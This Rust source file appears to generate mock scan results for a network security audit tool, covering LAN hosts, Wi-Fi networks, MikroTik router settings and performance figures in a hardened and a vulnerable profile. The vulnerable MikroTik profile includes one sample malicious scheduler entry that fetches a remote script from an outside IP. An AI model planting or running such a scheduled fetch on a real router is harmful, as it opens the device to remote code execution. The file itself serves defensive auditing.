use crate::types::*;
use serde_json::json;

pub fn mock_lan_data(scope: &[String], profile: &str) -> LanScanData {
    let hardened = profile.eq_ignore_ascii_case("hardened");
    let hosts = vec![
        LanHost {
            ip: "192.168.88.1".into(),
            mac: "DC:2C:6E:11:22:01".into(),
            hostname: Some("gw-mikrotik".into()),
            vendor: Some("MikroTik".into()),
            known: true,
            device_type: "router".into(),
            open_ports: if hardened {
                vec![
                    PortInfo { port: 22, service: "ssh".into(), banner: Some("SSH-2.0-ROSSSH".into()) },
                    PortInfo { port: 8729, service: "routeros-api-ssl".into(), banner: None },
                ]
            } else {
                vec![
                    PortInfo { port: 21, service: "ftp".into(), banner: Some("220 MikroTik FTP".into()) },
                    PortInfo { port: 22, service: "ssh".into(), banner: Some("SSH-2.0-ROSSSH".into()) },
                    PortInfo { port: 23, service: "telnet".into(), banner: Some("MikroTik Login".into()) },
                    PortInfo { port: 80, service: "http".into(), banner: Some("RouterOS WebFig".into()) },
                    PortInfo { port: 8291, service: "winbox".into(), banner: None },
                    PortInfo { port: 8728, service: "routeros-api".into(), banner: None },
                ]
            },
        },
        LanHost {
            ip: "192.168.88.10".into(),
            mac: "B8:27:EB:44:55:10".into(),
            hostname: Some("nas-escritorio".into()),
            vendor: Some("Synology".into()),
            known: true,
            device_type: "server".into(),
            open_ports: if hardened {
                vec![PortInfo { port: 22, service: "ssh".into(), banner: Some("SSH-2.0-OpenSSH".into()) }]
            } else {
                vec![
                    PortInfo { port: 22, service: "ssh".into(), banner: Some("SSH-2.0-OpenSSH".into()) },
                    PortInfo { port: 445, service: "smb".into(), banner: None },
                ]
            },
        },
        LanHost {
            ip: "192.168.88.25".into(),
            mac: "40:B0:76:90:12:25".into(),
            hostname: Some("ws-financeiro-01".into()),
            vendor: Some("ASUSTek".into()),
            known: true,
            device_type: "workstation".into(),
            open_ports: if hardened {
                vec![]
            } else {
                vec![PortInfo { port: 3389, service: "rdp".into(), banner: None }]
            },
        },
        LanHost {
            ip: "192.168.88.44".into(),
            mac: "EC:71:DB:33:88:44".into(),
            hostname: Some("cam-recepcao-01".into()),
            vendor: Some("Hikvision".into()),
            known: true,
            device_type: "iot".into(),
            open_ports: if hardened {
                vec![]
            } else {
                vec![
                    PortInfo { port: 23, service: "telnet".into(), banner: Some("BusyBox telnetd".into()) },
                    PortInfo { port: 5900, service: "vnc".into(), banner: None },
                ]
            },
        },
        LanHost {
            ip: "192.168.88.77".into(),
            mac: "AA:BB:CC:DD:EE:77".into(),
            hostname: None,
            vendor: Some("Desconhecido".into()),
            known: hardened,
            device_type: if hardened { "workstation".into() } else { "unknown".into() },
            open_ports: vec![],
        },
    ];

    let duplicate_ips = if hardened {
        vec![]
    } else {
        vec![DuplicateIp {
            ip: "192.168.88.44".into(),
            macs: vec!["EC:71:DB:33:88:44".into(), "02:11:22:33:44:55".into()],
        }]
    };

    LanScanData {
        scope: scope.to_vec(),
        unknown_hosts_count: hosts.iter().filter(|h| !h.known).count(),
        cleartext_ports_count: hosts
            .iter()
            .flat_map(|h| &h.open_ports)
            .filter(|p| matches!(p.port, 21 | 23))
            .count(),
        sensitive_ports_count: hosts
            .iter()
            .flat_map(|h| &h.open_ports)
            .filter(|p| matches!(p.port, 445 | 3389 | 5900 | 8291 | 8728))
            .count(),
        duplicate_ips_count: duplicate_ips.len(),
        duplicate_ips,
        rogue_dhcp_detected: !hardened,
        rogue_dhcp_servers: if hardened { vec![] } else { vec!["192.168.88.77".into()] },
        segmentation_present: hardened,
        hosts,
    }
}

pub fn mock_wifi_data(profile: &str) -> WifiScanData {
    let hardened = profile.eq_ignore_ascii_case("hardened");
    let networks = if hardened {
        vec![
            WifiNetwork {
                ssid: "Corp-Interna-5G".into(),
                bssid: "DC:2C:6E:11:22:10".into(),
                channel: 36,
                band: "5GHz".into(),
                channel_width_mhz: 80,
                signal_pct: 92,
                encryption: "WPA3-SAE".into(),
                wps_enabled: false,
                default_ssid: false,
                client_isolation: false,
                is_guest_network: false,
                connected_clients: Some(14),
            },
            WifiNetwork {
                ssid: "Corp-Visitantes".into(),
                bssid: "DC:2C:6E:11:22:11".into(),
                channel: 6,
                band: "2.4GHz".into(),
                channel_width_mhz: 20,
                signal_pct: 84,
                encryption: "WPA2-AES".into(),
                wps_enabled: false,
                default_ssid: false,
                client_isolation: true,
                is_guest_network: true,
                connected_clients: Some(4),
            },
        ]
    } else {
        vec![
            WifiNetwork {
                ssid: "MikroTik-2201".into(),
                bssid: "DC:2C:6E:11:22:10".into(),
                channel: 3,
                band: "2.4GHz".into(),
                channel_width_mhz: 40,
                signal_pct: 90,
                encryption: "WPA-TKIP".into(),
                wps_enabled: true,
                default_ssid: true,
                client_isolation: false,
                is_guest_network: false,
                connected_clients: Some(18),
            },
            WifiNetwork {
                ssid: "IoT-Legado".into(),
                bssid: "DC:2C:6E:11:22:12".into(),
                channel: 8,
                band: "2.4GHz".into(),
                channel_width_mhz: 20,
                signal_pct: 78,
                encryption: "WEP".into(),
                wps_enabled: true,
                default_ssid: false,
                client_isolation: false,
                is_guest_network: false,
                connected_clients: Some(6),
            },
        ]
    };

    WifiScanData {
        platform: "mock".into(),
        weak_encryption_count: networks
            .iter()
            .filter(|n| matches!(n.encryption.as_str(), "Open" | "WEP" | "WPA-TKIP"))
            .count(),
        wps_enabled_count: networks.iter().filter(|n| n.wps_enabled).count(),
        default_ssid_count: networks.iter().filter(|n| n.default_ssid).count(),
        overlapping_channels_24ghz: !hardened,
        wide_channel_24ghz: networks.iter().any(|n| n.band == "2.4GHz" && n.channel_width_mhz >= 40),
        client_isolation_enabled: hardened,
        guest_network_present: networks.iter().any(|n| n.is_guest_network),
        networks,
    }
}

pub fn mock_mikrotik_data(profile: &str) -> MikrotikData {
    let hardened = profile.eq_ignore_ascii_case("hardened");
    if hardened {
        MikrotikData {
            identity: "GW-Matrix-RB4011".into(),
            model: "RB4011iGS+5HacQ2HnD".into(),
            routeros_version: "7.16.2".into(),
            routerboard_current_firmware: "7.16.2".into(),
            routerboard_upgrade_firmware: "7.16.2".into(),
            users: vec![
                RosUser { name: "admin".into(), group: "full".into(), disabled: true, has_strong_password: true },
                RosUser { name: "netops_eduardo".into(), group: "full".into(), disabled: false, has_strong_password: true },
            ],
            weak_password_policy: false,
            services: vec![
                RosService { name: "ssh".into(), port: 22, disabled: false, address: "192.168.88.0/24".into(), exposed_to_wan: false },
                RosService { name: "winbox".into(), port: 8291, disabled: false, address: "192.168.88.0/24".into(), exposed_to_wan: false },
                RosService { name: "api-ssl".into(), port: 8729, disabled: false, address: "192.168.88.0/24".into(), exposed_to_wan: false },
            ],
            enabled_insecure_services: vec![],
            management_exposed_wan: false,
            services_without_address_restriction: false,
            firewall_has_wan_input_drop: true,
            firewall_has_established_related: true,
            firewall_has_fasttrack: true,
            risky_dstnat_count: 0,
            open_dns_amplifier: false,
            upnp_enabled: false,
            mac_discovery_untrusted: false,
            snmp_default_community: false,
            ntp_enabled: true,
            remote_logging_enabled: true,
            has_recent_backup: true,
            bridge_vlan_filtering: true,
            has_bruteforce_protection: true,
            bandwidth_server_enabled: false,
            proxy_or_socks_enabled: false,
            suspicious_scripts_count: 0,
            suspicious_scripts: vec![],
            dhcp_without_limits: false,
            raw_masked_summary: json!({
                "identity": "GW-Matrix-RB4011",
                "routeros": "7.16.2",
                "snmp_community": "***MASKED***",
                "firewall_rules": 14
            }),
        }
    } else {
        MikrotikData {
            identity: "MikroTik-Matriz".into(),
            model: "RB4011iGS+5HacQ2HnD".into(),
            routeros_version: "7.10.0".into(),
            routerboard_current_firmware: "7.8".into(),
            routerboard_upgrade_firmware: "7.10.0".into(),
            users: vec![
                RosUser { name: "admin".into(), group: "full".into(), disabled: false, has_strong_password: false },
                RosUser { name: "suporte".into(), group: "full".into(), disabled: false, has_strong_password: false },
            ],
            weak_password_policy: true,
            services: vec![
                RosService { name: "telnet".into(), port: 23, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: true },
                RosService { name: "ftp".into(), port: 21, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: false },
                RosService { name: "www".into(), port: 80, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: true },
                RosService { name: "ssh".into(), port: 22, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: true },
                RosService { name: "api".into(), port: 8728, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: false },
                RosService { name: "winbox".into(), port: 8291, disabled: false, address: "0.0.0.0/0".into(), exposed_to_wan: true },
            ],
            enabled_insecure_services: vec!["telnet".into(), "ftp".into(), "www".into(), "api".into()],
            management_exposed_wan: true,
            services_without_address_restriction: true,
            firewall_has_wan_input_drop: false,
            firewall_has_established_related: false,
            firewall_has_fasttrack: false,
            risky_dstnat_count: 2,
            open_dns_amplifier: true,
            upnp_enabled: true,
            mac_discovery_untrusted: true,
            snmp_default_community: true,
            ntp_enabled: false,
            remote_logging_enabled: false,
            has_recent_backup: false,
            bridge_vlan_filtering: false,
            has_bruteforce_protection: false,
            bandwidth_server_enabled: true,
            proxy_or_socks_enabled: true,
            suspicious_scripts_count: 1,
            suspicious_scripts: vec!["sched-update-check -> /tool fetch url=\"http://198.51.100.42/m.rsc\"".into()],
            dhcp_without_limits: true,
            raw_masked_summary: json!({
                "identity": "MikroTik-Matriz",
                "routeros": "7.10.0",
                "snmp_community": "***MASKED***",
                "firewall_rules": 3
            }),
        }
    }
}

pub fn mock_perf_data(gateway: &str, profile: &str) -> PerformanceData {
    let hardened = profile.eq_ignore_ascii_case("hardened");
    if hardened {
        PerformanceData {
            gateway_ip: gateway.to_string(),
            gateway_latency_ms: 1.4,
            gateway_jitter_ms: 0.3,
            gateway_packet_loss_pct: 0.0,
            internet_target: "1.1.1.1".into(),
            internet_latency_ms: 11.8,
            internet_jitter_ms: 1.2,
            internet_packet_loss_pct: 0.0,
            dns_server: gateway.to_string(),
            dns_avg_ms: 14.5,
            effective_mtu: 1500,
            throughput_mbps: Some(485.0),
            traceroute_hops: vec![gateway.to_string(), "100.64.0.1".into(), "1.1.1.1".into()],
            router_cpu_pct: 18.0,
            router_ram_pct: 34.0,
            qos_configured: true,
            conntrack_usage_pct: 12.0,
            interface_errors_total: 0,
        }
    } else {
        PerformanceData {
            gateway_ip: gateway.to_string(),
            gateway_latency_ms: 14.6,
            gateway_jitter_ms: 7.4,
            gateway_packet_loss_pct: 0.0,
            internet_target: "1.1.1.1".into(),
            internet_latency_ms: 48.2,
            internet_jitter_ms: 19.5,
            internet_packet_loss_pct: 2.5,
            dns_server: gateway.to_string(),
            dns_avg_ms: 135.0,
            effective_mtu: 1452,
            throughput_mbps: Some(112.4),
            traceroute_hops: vec![gateway.to_string(), "100.64.0.1".into(), "1.1.1.1".into()],
            router_cpu_pct: 84.0,
            router_ram_pct: 68.0,
            qos_configured: false,
            conntrack_usage_pct: 79.0,
            interface_errors_total: 42,
        }
    }
}
